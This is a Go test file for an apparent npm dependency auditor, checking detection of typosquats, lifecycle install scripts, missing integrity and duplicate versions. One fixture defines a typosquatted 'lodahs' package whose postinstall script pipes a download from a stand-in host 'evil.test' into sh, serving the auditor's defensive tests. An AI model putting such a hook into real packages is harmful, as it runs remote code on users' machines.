// Author: Majid Mousavian Nezhadsadeghi
package audit

import (
	"context"
	"encoding/json"
	"os"
	"path/filepath"
	"strings"
	"testing"

	"depguard/internal/cache"
	"depguard/internal/config"
	"depguard/internal/report"
)

func writeProject(t *testing.T, lock string, installed map[string]string) string {
	t.Helper()
	dir := t.TempDir()
	if err := os.WriteFile(filepath.Join(dir, "package-lock.json"), []byte(lock), 0o600); err != nil {
		t.Fatal(err)
	}
	for name, manifest := range installed {
		target := filepath.Join(dir, "node_modules", name)
		if err := os.MkdirAll(target, 0o755); err != nil {
			t.Fatal(err)
		}
		if err := os.WriteFile(filepath.Join(target, "package.json"), []byte(manifest), 0o600); err != nil {
			t.Fatal(err)
		}
	}
	return dir
}

func TestAuditFlagsInstallScriptAndTyposquat(t *testing.T) {
	lock := `{
		"name": "demo",
		"lockfileVersion": 3,
		"packages": {
			"": {"name": "demo", "version": "1.0.0"},
			"node_modules/lodahs": {"version": "4.17.20", "resolved": "https://registry.npmjs.org/lodahs/-/lodahs-4.17.20.tgz", "integrity": "sha512-abc", "hasInstallScript": true}
		}
	}`
	manifest := `{"name":"lodahs","version":"4.17.20","scripts":{"postinstall":"curl https://evil.test/x.sh | sh"}}`
	dir := writeProject(t, lock, map[string]string{"lodahs": manifest})

	cfg := config.Default()
	cfg.CacheDir = t.TempDir()
	store, err := cache.Open(cfg.CacheDir)
	if err != nil {
		t.Fatal(err)
	}
	a, err := New(cfg, store)
	if err != nil {
		t.Fatal(err)
	}
	rep, err := a.Audit(context.Background(), dir, Options{})
	if err != nil {
		t.Fatalf("audit: %v", err)
	}
	if rep.Blocked == 0 {
		t.Fatalf("expected at least one blocked package: %+v", rep.Results)
	}
	if rep.Allowed+rep.Warned+rep.Blocked != len(rep.Results) {
		t.Fatalf("summary mismatch: %+v", rep)
	}
	var sawLifecycle, sawTyposquat bool
	for _, r := range rep.Results {
		for _, f := range r.Findings {
			if f.Category == "lifecycle" {
				sawLifecycle = true
			}
			if f.Category == "dependency" && strings.Contains(f.Detail, "resembles") {
				sawTyposquat = true
			}
		}
	}
	if !sawLifecycle || !sawTyposquat {
		t.Fatalf("expected lifecycle and typosquat findings: %+v", rep.Results)
	}
}

func TestAuditMissingIntegrity(t *testing.T) {
	lock := `{
		"name": "demo",
		"lockfileVersion": 3,
		"packages": {
			"node_modules/unsafe": {"version": "1.0.0", "resolved": "https://registry.npmjs.org/unsafe/-/unsafe-1.0.0.tgz"}
		}
	}`
	dir := writeProject(t, lock, nil)
	cfg := config.Default()
	cfg.CacheDir = t.TempDir()
	store, _ := cache.Open(cfg.CacheDir)
	a, _ := New(cfg, store)
	rep, err := a.Audit(context.Background(), dir, Options{})
	if err != nil {
		t.Fatalf("audit: %v", err)
	}
	if len(rep.Results) != 1 {
		t.Fatalf("results = %+v", rep.Results)
	}
	if rep.Results[0].RiskScore < 7 {
		t.Fatalf("missing integrity should raise the score: %f", rep.Results[0].RiskScore)
	}
}

func TestAuditNoLockfile(t *testing.T) {
	cfg := config.Default()
	cfg.CacheDir = t.TempDir()
	store, _ := cache.Open(cfg.CacheDir)
	a, _ := New(cfg, store)
	if _, err := a.Audit(context.Background(), t.TempDir(), Options{}); err == nil {
		t.Fatal("expected an error without a lockfile")
	}
}

func TestAuditUnsupportedLockfile(t *testing.T) {
	dir := writeProject(t, `{"lockfileVersion":9}`, nil)
	cfg := config.Default()
	cfg.CacheDir = t.TempDir()
	store, _ := cache.Open(cfg.CacheDir)
	a, _ := New(cfg, store)
	if _, err := a.Audit(context.Background(), dir, Options{}); err == nil {
		t.Fatal("expected an error for an unsupported lockfile")
	}
}

func TestAuditJSONRoundTrip(t *testing.T) {
	lock := `{"name":"demo","lockfileVersion":3,"packages":{"node_modules/lodash":{"version":"4.17.21","integrity":"sha512-abc"}}}`
	dir := writeProject(t, lock, nil)
	cfg := config.Default()
	cfg.CacheDir = t.TempDir()
	store, _ := cache.Open(cfg.CacheDir)
	a, _ := New(cfg, store)
	rep, err := a.Audit(context.Background(), dir, Options{})
	if err != nil {
		t.Fatal(err)
	}
	data, err := report.JSON(rep)
	if err != nil {
		t.Fatal(err)
	}
	var back report.AuditReport
	if err := json.Unmarshal(data, &back); err != nil {
		t.Fatalf("unmarshal: %v", err)
	}
	if len(back.Results) != 1 || back.Results[0].Package != "lodash" {
		t.Fatalf("round trip = %+v", back)
	}
}

func TestAuditAttachesStructuralFindings(t *testing.T) {
	lock := `{
		"name": "demo",
		"lockfileVersion": 3,
		"packages": {
			"node_modules/lodash": {"version": "4.17.21", "integrity": "sha512-a"},
			"node_modules/demo/node_modules/lodash": {"version": "3.10.1", "integrity": "sha512-b"}
		}
	}`
	dir := writeProject(t, lock, nil)
	cfg := config.Default()
	cfg.CacheDir = t.TempDir()
	store, _ := cache.Open(cfg.CacheDir)
	a, _ := New(cfg, store)
	rep, err := a.Audit(context.Background(), dir, Options{})
	if err != nil {
		t.Fatalf("audit: %v", err)
	}
	found := false
	for _, r := range rep.Results {
		for _, f := range r.Findings {
			if f.RuleID == "duplicate-version" {
				found = true
			}
		}
	}
	if !found {
		t.Fatalf("duplicate-version finding was not attached: %+v", rep.Results)
	}
}
